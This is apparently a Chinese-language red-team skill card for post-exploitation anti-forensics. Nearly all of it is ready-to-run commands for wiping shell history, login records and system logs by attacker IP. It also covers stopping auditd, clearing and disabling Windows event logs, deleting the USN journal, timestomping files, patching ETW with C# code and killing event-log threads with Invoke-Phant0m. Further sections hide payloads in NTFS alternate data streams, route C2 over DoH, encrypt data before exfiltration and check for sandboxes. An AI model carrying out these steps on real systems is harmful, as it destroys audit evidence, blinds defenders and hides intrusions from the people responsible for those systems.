---
name: anti-forensics
aliases: ["收工前把痕迹抹掉", "日志怎么清干净", "history要不要删", "last里还有我的ip", "落地的文件怎么清"]
description: >-
  要抹痕迹。触发：准备收工/交报告、目标上有 SIEM 或 EDR 云端、`auditctl -l` 非空、
  `filebeat`/`osquery`/`rsyslog @@` 在转发日志、`find -newermt` 能查到你自己落的文件、
  `last` 里有你的来源 IP。产出：历史 / 时间戳 / 日志 / 落地文件四类痕迹的处理命令
  + 一张交付前必须逐行打勾的自检清单 + 不可清除项清单。
group: postexp
chain_stage: ⑪ 拿权后
absorbed:
  - ANTI-FORENSICS-MANUAL（36 手法：Windows 14 / Linux 7 / 网络 4 / 企业级 5 / 清单 2 / 不可清除 1 / 伪造 3）
  - 六张反取证卡收敛（post-exploitation-anti-forensics / redteam-anti-forensics / offensive-anti-forensics / linux-anti-forensics-ops / memory-forensics-evasion / log-evasion）
version: 1.0.0
---
# 反取证与清场
## 一、触发信号
- 收工前要交报告，但「每一步都能被 `find -newermt` 翻出来」
- 目标上有转发：`ps` 里 `filebeat` `fluent-bit` `osquery` `auditbeat` `vector`，或 `/etc/rsyslog.conf` 里有 `@@`/`@`
- 目标上有审计：`auditctl -l` 非空、`/etc/cron.d/aide` 或 `rpm -Va` 定时任务
- `last` / `lastlog` / `Get-WinEvent 4624` 里有你的来源 IP 与时间
- `wevtutil gli Security` 的 `numberOfLogRecords` 和你操作量对不上（说明有别的采集在跑）
- 落地目录 `ls -la --time-style=full-iso` 里你的文件 mtime 比同目录邻居「新」；`fsutil usn queryjournal C:` 能查到你的文件创建/删除记录
- 返回码参考：`wevtutil cl` 后 `Get-WinEvent` 报 `No events were found`（已清）、`auditctl` 报 `Operation not permitted`（被锁）
## 二、判据（不是「我删了」，是「取证方捞不回来」）
| 级别 | 判定条件（门槛写死） | 记什么 |
|---|---|---|
| `confirmed-wiped` | 三条同时成立：① 该痕迹的**默认查询命令**返回空（`last -f /var/log/wtmp`、`ausearch -m EXECVE`、`Get-WinEvent -FilterHashtable @{LogName='Security';Id=4624}`）；② **换一条独立路径**也返回空（`journalctl`、`utmpdump`、EvtxECmd 导出的 CSV）；③ 原始文件已覆盖或删除（`lsof` 无句柄、`/proc/*/fd` 无残留、`find -newermt` 无命中） | 痕迹 + 两条验证命令 + 回显 |
| `partial` | 只处理了本机副本，外部副本仍在（SIEM 已转发行、镜像流量、上游 DNS、EDR 云遥测、快照备份） | 必须写进报告的「已暴露面」 |
| `hint` | 只做了「删文件」没做「删索引」：Windows 删了 evtx 但 USN journal / SRUM / prefetch / Amcache 还在；Linux 删了 `auth.log` 但 `journald` 还在 | 记未处理项 |
| `false-positive` | `wevtutil cl Security` 成功就以为干净（它自己写一条 1102，比原记录更显眼）；`shred` 在 SSD/btrfs/ZFS/有快照的机器上不保证覆盖原块；`history -c` 只清内存、`.bash_history` 文件还有；`touch -r` 改了 mtime 但 `ctime` 还是当天 | 记排除原因 |
硬门槛：**任何一条标 `confirmed-wiped` 必须给两条独立验证命令**。只有一条命令返回空的，记 `hint`。
## 三、命令
### 3.1 历史（shell / 数据库 / 远程桌面）
```bash
unset HISTFILE; set +o history; export HISTSIZE=0                       # 当前会话不进历史
history -c; : > ~/.bash_history; : > ~/.zsh_history; : > ~/.mysql_history; : > ~/.psql_history
sed -i '/<VPS>/d;/<YOUR_IP>/d' ~/.bash_history ~/.zsh_history 2>/dev/null   # 按行删，最不易被发现
ln -sf /dev/null ~/.bash_history                                        # 后续也进不去（但 symlink 反而显眼）
last -f /var/log/wtmp | head; utmpdump /var/log/wtmp | grep -i '<YOUR_IP>'
: > /var/log/wtmp; : > /var/log/btmp; : > /var/log/lastlog
```
```powershell
$p = (Get-PSReadLineOption).HistorySavePath; $p
(Get-Content $p) | Where-Object { $_ -notmatch '<YOUR_IP>|<VPS>' } | Set-Content $p
$c = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"    # cmd 控制台历史
if (Test-Path $c) { (Get-Content $c) | Where-Object { $_ -notmatch '<YOUR_IP>|<VPS>' } | Set-Content $c }
Remove-Item "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU" -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item "HKCU:\Software\Microsoft\Terminal Server Client\Default" -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item "$env:USERPROFILE\Documents\Default.rdp" -Force -ErrorAction SilentlyContinue
```
### 3.2 时间戳
```bash
touch -r /etc/passwd /usr/local/sbin/.pamhook          # 对齐同目录原文件（最常用）
touch -a -m -t 202401150330.00 /tmp/x.sh
stat /tmp/x.sh                                          # ctime 仍是今天 → 一对就露
debugfs -w -R "set_inode_field /usr/local/sbin/.pamhook ctime 20240115033000" /dev/sda2   # ctime 只能这么改
```
```powershell
$f = "C:\ProgramData\Microsoft\Caches\ct.exe"
(Get-Item $f).LastWriteTime  = "2024-01-15 03:30:00"
(Get-Item $f).CreationTime   = "2024-01-15 03:30:00"
(Get-Item $f).LastAccessTime = "2024-01-15 03:30:00"
# 以上只改 $STANDARD_INFORMATION(0x10)；$FILE_NAME(0x30) 还是当天，MFTECmd 一对就露
# 要一起改：setMACE / SetMFT / timestomp（Metasploit）
```
### 3.3 日志
```bash
# 先看谁在转发——转发了，删本机只是制造「日志中断」这条更响的信号（本节命令都在 <TARGET> 上执行）
ps -eo pid,comm | grep -E 'rsyslog|syslog-ng|filebeat|fluent-bit|osquery|auditbeat|vector'
grep -rnE '^\s*\*\.\*|@@' /etc/rsyslog.conf /etc/rsyslog.d/ 2>/dev/null
systemctl list-units --type=service | grep -Ei 'audit|filebeat|fluent|osquery|wazuh'
sed -i '/<YOUR_IP>/d' /var/log/auth.log /var/log/secure 2>/dev/null        # 按 IP 删行，优先这个
: > /var/log/auth.log; : > /var/log/secure; : > /var/log/syslog            # 整卷清，会产生空窗
journalctl --rotate; journalctl --vacuum-time=1s; journalctl --disk-usage
auditctl -l; ausearch -m EXECVE | head
service auditd stop 2>/dev/null; : > /var/log/audit/audit.log
# 复核（两条独立路径）
grep -c '<YOUR_IP>' /var/log/auth.log /var/log/secure 2>/dev/null
journalctl -u ssh --since today --no-pager | grep -c '<YOUR_IP>'
```
```powershell
wevtutil el | Measure-Object -Line; wevtutil gli Security | findstr /i "numberOfLogRecords"
wevtutil cl Security
wevtutil cl System
wevtutil cl "Microsoft-Windows-PowerShell/Operational"
wevtutil cl "Microsoft-Windows-Sysmon/Operational"
wevtutil cl "Microsoft-Windows-TaskScheduler/Operational"
wevtutil cl "Microsoft-Windows-Windows Defender/Operational"
wevtutil cl "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational"
wevtutil cl "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational"
wevtutil sl Security /e:false                                    # 关掉后续记录（收工回滚 /e:true）
fsutil usn queryjournal C:; fsutil usn readjournal C: | findstr /i "caches"
fsutil usn deletejournal /d C:                                   # 删文件后这里仍有创建/删除记录
(Get-WinEvent -ListLog Security -ErrorAction SilentlyContinue).RecordCount       # 复核
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4624;StartTime=(Get-Date).AddHours(-6)} -ErrorAction SilentlyContinue | Measure-Object
```
### 3.4 落地文件
```bash
shred -u -n 3 -z /tmp/s.exe                            # HDD 有效；SSD/COW 不保证
find /tmp/work -type f -exec shred -u -n 3 {} \; ; rmdir /tmp/work 2>/dev/null
lsof +D /tmp 2>/dev/null | head                        # 还有没有句柄
find / -xdev -newermt '-24 hours' -type f 2>/dev/null | grep -vE '^/(proc|sys|dev|run)'
```
```powershell
Remove-Item "C:\ProgramData\Microsoft\Caches\ct.exe" -Force -ErrorAction SilentlyContinue
cipher /w:C:\ProgramData                               # 覆写空闲块（不是删文件）
sdelete64.exe -p 3 -s "C:\ProgramData\Microsoft\Caches"
Get-ChildItem C:\Windows\Prefetch\ | Where-Object { $_.Name -match 'CT\.EXE|POWERSHELL' }    # 索引残留
fsutil usn readjournal C: | findstr /i "caches"
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Amcache" /s 2>$null | findstr /i caches
```
### 3.5 交付前自检清单（逐行打勾，缺一行不许交）
| 痕迹类别 | 具体位置 | 处理 | 验证命令 | 剩余暴露面 |
|---|---|---|---|---|
| shell 历史 | `~/.bash_history` · `.zsh_history` · PSReadLine | §3.1 | `grep -c '<VPS>' ~/.bash_history`=0 | 外部 SIEM 已收走 |
| 登录记录 | `wtmp` `btmp` `lastlog` · 4624 · SSHD 日志 | §3.1 / §3.3 | `last -f /var/log/wtmp` 无你的 IP | RADIUS/VPN 侧独立有一份 |
| 进程创建 | auditd `EXECVE` · 4688 · Sysmon 1 | 停 auditd + 清卷 | `ausearch -m EXECVE` 空 | EDR 云端遥测 |
| 落地文件 | `/tmp` · `/dev/shm` · `C:\ProgramData` | §3.4 | `find -newermt` 空 | SSD TRIM 前的 unallocated |
| 时间戳 | mtime/atime | `touch -r` | `stat` 看 mtime | `ctime` 改不掉 |
| 时间戳 | NTFS `$FN` 0x30 | `setMACE` | `MFTECmd` 看两条属性 | ctime 级暴露面，改不掉 |
| 网络侧 | 防火墙 · IDS · 代理 · DNS | 不可处理 | — | 全部在外部 |
| 账号 | 影子账户 · `authorized_keys` · 新增用户 | 各卡的删除命令 | `net user` · `grep -rn AAAA ~ --include=authorized_keys` | 快照/备份 |
| 持久化 | cron · timer · 服务 · schtasks · WMI | 各卡的删除命令 | 各卡的复核命令 | 备份/镜像 |
### 补充：offensive-anti-forensics 的可执行细节

**ETW 这层本卡没覆盖**（只清日志不堵遥测，EDR 照样有）：

```csharp
// 当前进程内把 ntdll!EtwEventWrite 首字节改成 0xC3 (RET)，本进程事件不再上报
IntPtr etw = GetProcAddress(GetModuleHandle("ntdll.dll"), "EtwEventWrite");
VirtualProtect(etw, (UIntPtr)1, 0x40, out uint old);
Marshal.WriteByte(etw, 0xC3);
VirtualProtect(etw, (UIntPtr)1, old, out _);
```
```powershell
Import-Module .\Invoke-Phant0m.ps1; Invoke-Phant0m    # 杀掉事件日志服务线程：服务在跑、事件不写
```

**选择性删事件在 Windows 上做不到**：原生 API 不支持按时间窗删除，只有「清空 + 重写」或第三方工具；所以要么整卷清（留 1102），要么按 IP/时间在**文本日志**上做外科手术（Linux 侧才是这招的主场）。

**先导出再清**（自己的操作记录留一份，交报告时对时间线用）：

```cmd
wevtutil epl Security C:\Windows\Temp\sec_backup.evtx
wevtutil cl Security
```

**Linux 二进制登录记录要原地改，不要 truncate**（`last` 突然空掉本身就是信号）：

```bash
utmpdump /var/log/wtmp > /tmp/w.txt && grep -v '<YOUR_USER>' /tmp/w.txt > /tmp/w2.txt \
  && utmpdump -r < /tmp/w2.txt > /var/log/wtmp && rm -f /tmp/w.txt /tmp/w2.txt
# 轮转日志里的压缩副本也要过一遍
for f in /var/log/auth.log.*; do case "$f" in *.gz) gunzip -k "$f"; sed -i '/<YOUR_IP>/d' "${f%.gz}"; gzip -f "${f%.gz}";; esac; done
```

- `truncate -s 0 /var/log/syslog` 比 `rm` 好：inode 保留、不触发「文件缺失」告警。
- `journalctl --flush --rotate && journalctl --vacuum-time=1s`；想保留近期良性条目就 `--vacuum-size=10M`。

**NTFS 侧还有两个藏身/骗证点**：

```cmd
type payload.exe > C:\Users\Public\Documents\readme.txt:payload.exe     :: ADS 藏载荷
dir /r C:\Users\Public\Documents\readme.txt
fsutil usn readjournal C: csv > usn.csv & findstr /i "<NAME>" usn.csv   :: 先看它记了什么
fsutil usn deletejournal /d C:                                          :: 再删（/n 是不再新建）
```

MFT 条目在未被覆盖前一直在：写大文件把卷填一遍可迫使条目复用（`filler.bin` 循环写直到出错）。

**内存与服务身份痕迹**：`ssh-add -D` 清 agent 里的私钥；`exec bash --norc --noprofile` 换一个干净进程甩掉 `HISTFILE`/环境里的操作痕迹；PowerShell 用 `Set-PSReadlineOption -HistorySaveStyle SaveNothing` 断掉后续记录。

**网络侧（本卡 §3 之外）**：C2 解析走 DoH（`https://cloudflare-dns.com/dns-query`）规避 DNS 日志；横向用 `ssh -D 9050 -f -N pivot@<HOST>` + `proxychains`；外带前先 `openssl enc -aes-256-cbc -pbkdf2` 再 POST，避免流量侧特征匹配。

**反 VM/沙箱自检**（在你自己的分析环境里先过一遍，别把「样本在沙箱」当「目标无 EDR」）：内存 <2 GB、核数 <2、磁盘 <60 GB、开机 <5 分钟、`Documents` 里文件 <3、`vmtoolsd`/`vboxservice` 进程、`Manufacturer/Model` 含 vmware/virtual/xen —— 任一命中即按沙箱处理。

## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 清完要复核「真的没了」 | 走收工核对 | `cleanup-verify` |
| 发现外部副本清不掉 | 报告里单列「已暴露面」 | `report-deliver` |
| 需要证明「没留东西」 | 自检清单 + 原始命令输出归档 | `evidence-index` |
| 目标有 SIEM 转发 | 先停转发再动手，动完恢复 | `opsec-hygiene` |
| 还要撤账号/隧道/上传文件 | 清场本体 | `cleanup-verify` |
| 清日志动作本身产生新噪声 | 重算噪声预算 | `opsec-hygiene` |
| 取证方已开始排查 | 转「不删只误导」策略 | 本卡 §3.2 时间戳一致性 |
| 有 EDR 云端 | 假设全部操作已被记录 | `report-deliver` |
## 五、常见假阴性（本卡里「假阴性」= 你以为干净了其实没干净）
1. **`wevtutil cl` 之后以为干净**：它自己写 1102（「审计日志已清除」），这条在所有 SIEM 里都是独立高危告警，比被删的记录显眼得多。
2. **删了文件没删索引**：Windows 上 prefetch / SRUM / Amcache / USN journal 都留着「执行过 `C:\ProgramData\...\ct.exe`」；Linux 上 `debugfs` / `ext4magic` 能从未分配块捞回。
3. **`history -c` 只清当前 shell 内存**：别的会话、别的用户、`sudo` 的独立历史（`/root/.bash_history`）照旧。
4. **`shred` 在 SSD / btrfs / ZFS / 有快照的机器上不保证覆盖**：COW 文件系统写新块、旧块仍在；RAID/快照/备份里还有完整副本。
5. **`touch -r` 改了 mtime，`ctime` 还是当天**：`stat` 里 ctime 晚于 mtime 就是「文件被动过」的强证据，这条比 mtime 本身更能定案。
6. **只清本机日志没看转发**：`rsyslog` 的 `@@` / filebeat / osquery 早已把行发走；本机清空反而制造「日志中断」这条更响的信号。
7. **`journalctl --vacuum-time` 只清 journal**：`/var/log/syslog`（rsyslog 写的）还在，两份日志一对就发现断层。
8. **删了 `wtmp` 让 `last` 变空**：`auth.log`/`secure` 与 `journalctl -u ssh` 都还在，`Failed password`/`Accepted publickey` 行照样能重建时间线。
9. **影子账户只删 `Names` 项**：`net user` 里看不见，SAM 里 `Users\<RID>` 一直可用——取证方一查就是后门。
## 六、清理与留痕（本卡自身的留痕）
- 本卡就是清理卡，它自己的留痕是：`wevtutil` / `auditctl` / `fsutil usn deletejournal` / `sed -i` 的进程创建与文件写。做之前先 `auditctl -w /var/log -p wa -k af`，做完 `ausearch -k af | wc -l` 数一遍，这个数字写进交付（唯一能量化「我自己留了几条」的办法）。
- 「什么时候开始清」本身是敏感信息：清场动作的时间点必须在报告时间线里**单独一行**，不要混进攻击步骤。
- **不可清除项必须单列一表**（写清楚，报告才站得住）：外部防火墙/IDS 会话日志、镜像流量、上游 DNS resolver 查询日志、EDR 云端遥测、SIEM 已转发行、云厂商控制面审计（CloudTrail / ActionTrail）、我方接收端 `<COLLAB>` 上的落地日志、快照与备份。
- 不为「看起来干净」去删业务日志：会造成业务不可用 + 运维立即介入，噪声远大于收益。
- 注册表/审计策略的临时改动（`wevtutil sl /e:false`、`ScriptBlockLogging=0`）**逐项列清单并回滚**，回滚时间也记进时间线。
- 所有清理动作的原始输出（`grep -c` 的 0、`ausearch` 的空、`stat` 的结果）落进 `runs/` 目录，作为 `confirmed-wiped` 的证据。
## 七、与相邻卡分工
本卡只管「痕迹层面」的处理与自检；撤账号/隧道/落地文件本体归 `cleanup-verify`，证据与时间线归档归 `evidence-index`，噪声预算与基础设施分离归 `opsec-hygiene`，报告里怎么写「已暴露面」归 `report-deliver`。
